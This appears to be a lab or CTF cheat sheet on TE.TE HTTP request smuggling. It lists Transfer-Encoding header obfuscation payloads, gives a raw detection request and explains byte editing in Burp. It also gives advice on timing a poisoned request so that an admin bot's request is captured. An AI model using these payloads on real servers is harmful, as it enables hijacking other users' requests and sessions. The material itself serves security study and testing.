# TE.TE

Both ends do `Transfer-Encoding`. Obfuscate the TE header so exactly one stops honouring it, collapsing to CL.TE or TE.CL. Try each variant until one flips the behaviour:

```
Transfer-Encoding: testchunked      # substring
Transfer-Encoding : chunked         # space before colon
Transfer-Encoding:<0x09>chunked     # horizontal tab (hex)
Transfer-Encoding:<0x0b>chunked     # vertical tab (hex)
 Transfer-Encoding: chunked         # leading space
Transfer-encoding: chunked          # case change
Transfer-Encoding: chunked + Transfer-Encoding: identity   # duplicate
```

Leniency varies (Apache/Nginx strict, Gunicorn lenient, HAProxy config-dependent) - log what works against each stack.

---

## Detection

Send the baseline, apply one obfuscation, send again on the same connection; a **405** on the second response confirms the variant:

```http
POST / HTTP/1.1
Host: tete.htb
Content-Length: 10
Transfer-Encoding: chunked

0

HELLO
```

---

## Non-printable bytes in Burp

Repeater -> **Hex** tab -> double-click the `0x20` after the `:` -> set `09` (tab) or `0b` (VT) -> back to Raw. (`09` tab, `0a` LF, `0b` VT, `0d` CR, `20` space.) Then smuggle as usual with a dangling dummy header.

## Timing the admin

Keep a poison pending so the bot (~10 s interval) lands on it: Burp **Intruder -> Null payloads -> throttle 1000 ms**.
